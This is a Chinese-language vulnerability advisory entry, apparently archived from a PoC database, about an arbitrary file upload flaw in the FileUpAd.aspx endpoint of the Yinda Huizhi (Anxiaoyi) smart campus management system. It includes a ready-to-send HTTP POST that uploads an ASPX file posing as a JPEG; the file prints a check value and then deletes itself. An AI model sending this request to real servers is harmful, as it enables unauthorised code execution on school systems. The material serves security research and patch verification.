---
title: 银达汇智智慧校园(安校易)管理系统 FileUpAd.aspx 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 银达汇智智慧校园 管理系统
published: '2024-08-15'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/4c2519b9-483f-4402-b7d8-7a096dcd96dd
biupoc_url: https://poc.biu.life/ti/VTCj7LOAqfJ8ofGMFZ-rmoQiBb6xuRHU4V2X5EPFmPIshn6U_csWYAfqh__Fkv57hqNVUnuS2ZHmb0Sn3gdEQcVGCsLeng-SHkjZZmHcgTtCBgDyW30NvEGDxMNIuIrnw5LAEOrPRmJaQ0whEKTApao
references:
- https://stack.chaitin.com/vuldb/detail/4c2519b9-483f-4402-b7d8-7a096dcd96dd
---

# 银达汇智智慧校园(安校易)管理系统 FileUpAd.aspx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VTCj7LOAqfJ8ofGMFZ-rmoQiBb6xuRHU4V2X5EPFmPIshn6U_csWYAfqh__Fkv57hqNVUnuS2ZHmb0Sn3gdEQcVGCsLeng-SHkjZZmHcgTtCBgDyW30NvEGDxMNIuIrnw5LAEOrPRmJaQ0whEKTApao) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：银达汇智智慧校园 管理系统
- **收录日期**：2024-08-15
- **PoC 状态**：Public

## 描述

银达汇智智慧校园(安校易)管理系统的 FileUpAd.aspx 接口存在任意文件上传漏洞。攻击者可以通过发送特制的POST请求，利用该接口上传包含恶意代码的文件（例如ASPX文件），并在服务器上执行该文件。由于缺乏对上传文件类型和路径的有效验证，攻击者能够上传并执行任意代码，从而控制服务器或进行其他恶意操作。

## PoC

```http
POST /Module/FileUpPage/FileUpAd.aspx?file_tmid=bdkx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 261
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarycqjvycfx
Cookie: ASP.NET_SessionId=vzlx4yv4akq1pzpzzkeumwqg
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

------WebKitFormBoundarycqjvycfx
Content-Disposition: form-data; name="File1"; filename="bdkx.aspx"
Content-Type: image/jpeg

<%@Page Language="C#"%>
<%Response.Write(40350*43697);System.IO.File.Delete(Request.PhysicalPath);%>
------WebKitFormBoundarycqjvycfx--
```

独立文件：[`pocs/2024/2024_银达汇智智慧校园-安校易-管理系统-fileupad-aspx-任意文件上传漏洞.http`](../../pocs/2024/2024_银达汇智智慧校园-安校易-管理系统-fileupad-aspx-任意文件上传漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/4c2519b9-483f-4402-b7d8-7a096dcd96dd
